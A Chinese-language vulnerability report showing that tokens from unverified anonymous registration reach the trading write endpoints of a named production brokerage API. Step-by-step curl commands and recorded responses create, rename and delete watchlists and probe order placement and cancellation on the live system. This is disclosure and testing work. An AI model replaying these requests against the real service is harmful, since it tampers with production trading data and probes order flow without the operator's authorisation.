# api.iolinversiones.com 交易域写面无授权（自选股写读删全链路 + 触达下单业务层）

## 结论
只用一次匿名企业开户注册（`gateway-api POST /business-account/register?api-version=1`，无邮箱验证/人机校验）
取得的 Bearer token，被生产券商 API `api.iolinversiones.com` 的**交易写面**接受：

| 操作 | 结果 |
|---|---|
| `POST /broker/watchlists` | `201` + `{"data":{"id":<n>,...}}`（真实创建用户对象） |
| `GET /broker/watchlists` | `200`，列表中出现该 id（服务端持久化） |
| `PUT /broker/watchlists/{id}` | `200 {"renamed":true}`，回读为新名 |
| `POST /broker/watchlists/{id}/items` | `200 {"added":true}`，回读 items 带实时行情 |
| `DELETE /broker/watchlists/{id}` 及 item | `200`，回读列表为空 |
| `POST /broker/orders`（非法 symbol） | `422 ORDER_REJECTED`（**非 401**，已进业务层） |
| `DELETE /broker/orders/{id}`（不存在） | `400` 校验错误（非 401） |

无 Authorization 的同请求一律 `401 {"message":"Authorization header is required"}` ⇒ 200/201 是真令牌校验通过，
不是"头存在性"绕过。

## 前置条件
- `gateway-api.invertironline.com` 与 `api.iolinversiones.com` 均公网可达；`curl --noproxy '*'`。
- 任意格式合法邮箱（实测不验证邮箱、无人机校验）。
- 请求间隔 ≥3.5s；token 有效期约 15 分钟（过期重新注册）。
- **写操作必须在授权范围内**，逐条记录自建对象 id，收尾前删干净，避免污染生产交易数据。

## 复现步骤

### 1) 取令牌
```http
POST /business-account/register?api-version=1 HTTP/1.1
Host: gateway-api.invertironline.com
Content-Type: application/json

{"email":"qa-<ts>@example-openmail.cc","password":"<REDACTED>","origen":1,"version":1}
```
实测 `200 / 1527B`，`access_token` 的 payload 含 `sub` 递增、`exp=iat+900`。

### 2) 基线阴性对照（关键，排除头存在性绕过）
```bash
curl -sk --noproxy '*' -i -X POST 'https://api.iolinversiones.com/broker/watchlists' \
  -H 'Content-Type: application/json' -d '{"name":"qa-wl-probe"}'
# 实测 401 {"error":{"message":"Authorization header is required","code":"UNAUTHORIZED"}}
```

### 3) 创建自选股（写生效）
```bash
curl -sk --noproxy '*' -X POST 'https://api.iolinversiones.com/broker/watchlists' \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"name":"qa-wl-<ts>"}'
# 实测 201 {"data":{"id":246550,"name":"qa-wl-<ts>","items":[],"items_count":0}}
```

### 4) 回读（证明落库而非只是返回 201）
```bash
curl -sk --noproxy '*' 'https://api.iolinversiones.com/broker/watchlists' -H "Authorization: Bearer $TOK"
# 实测 200 {"data":[{"id":246550,"name":"qa-wl-<ts>",...}]}
```

### 5) 门一：改名并回读（两次名称不同）
```bash
curl -sk --noproxy '*' -X PUT 'https://api.iolinversiones.com/broker/watchlists/246550' \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"name":"qa-wl2-<ts>"}'
# 200 {"data":{"id":246550,"name":"qa-wl2-<ts>","renamed":true}}
curl -sk --noproxy '*' 'https://api.iolinversiones.com/broker/watchlists/246550' -H "Authorization: Bearer $TOK"
# 200 {"name":"qa-wl2-<ts>"}
```

### 6) 加标的并回读实时行情
```bash
curl -sk --noproxy '*' -X POST 'https://api.iolinversiones.com/broker/watchlists/246550/items' \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"symbol":"GGAL","market":"BCBA"}'
# 200 {"added":true}
curl -sk --noproxy '*' 'https://api.iolinversiones.com/broker/watchlists/246550' -H "Authorization: Bearer $TOK"
# 200 items[{"symbol":"GGAL","market":"BCBA","name":"<发行人>","quote":{"last_price":5005,...}}]
```

### 7) 是否触达真实下单业务层（用非法 symbol，不产生真实订单）
```bash
curl -sk --noproxy '*' -X POST 'https://api.iolinversiones.com/broker/orders' \
  -H "Authorization: Bearer $TOK" -H "X-Idempotency-Key: $(uuidgen)" \
  -H 'Content-Type: application/json' \
  -d '{"symbol":"ZZZZ","market_id":"BCBA","side":"buy","order_type":"limit","quantity":1,
       "limit_price":0.01,"due_date":"2026-11-20","settlement_term":"T0"}'
# 实测 422 {"error":{"message":"The order was not accepted","code":"ORDER_REJECTED"}}
curl -sk --noproxy '*' -X DELETE 'https://api.iolinversiones.com/broker/orders/qa-nonexist-<ts>' \
  -H "Authorization: Bearer $TOK"
# 实测 400 {"error":{"message":"One or more validation errors occurred.","code":"UNKNOWN"}}
```

### 8) 清理（必做）
```bash
curl -X DELETE '.../broker/watchlists/246550/items/GGAL' -H "Authorization: Bearer $TOK"   # 200 removed:true
curl -X DELETE '.../broker/watchlists/246550'            -H "Authorization: Bearer $TOK"   # 200 deleted:true
curl '.../broker/watchlists'                             -H "Authorization: Bearer $TOK"   # 200 {"data":[]}
```

## 判据
1. `201` + 回读列表出现同一 id（服务端持久化，非仅返回）；
2. 改名后回读为新名（两个不同名称，排除静态回显）；
3. 无 Authorization 同请求 401（排除头存在性绕过）；
4. 下单/撤单返回 422/400 业务错误而非 401（说明已越过鉴权层，只是被业务规则拒）。

## 失败/误报排查
- `401`：token 过期（15 分钟）→ 重新注册；或 Authorization 头被代理/网关剥离。
- `404` 读 `/broker/watchlists/{他人id}`：本次同源 IDOR 探测为 404，**未见跨用户读取**，不要过度宣称。
- `400/422`：业务校验失败（非法 symbol/参数），仍属"已进入业务层"，不是鉴权失败。
- `500 INTERNAL_ERROR`：业务异常（如空户余额/基金校验），不要当权限拒绝。
- 写后不清理 → 污染目标生产数据，属红线。

## 影响与边界
匿名者可把任意"券商身份"写进生产交易域（创建/改名/删除自建自选股对象、写入标的与实时行情引用），
并且具备触达真实下单/撤单/回购/FCI 的业务通道（本次用非法 symbol 停在业务校验层，未产生真实订单）。
未见跨用户读取他人自选股。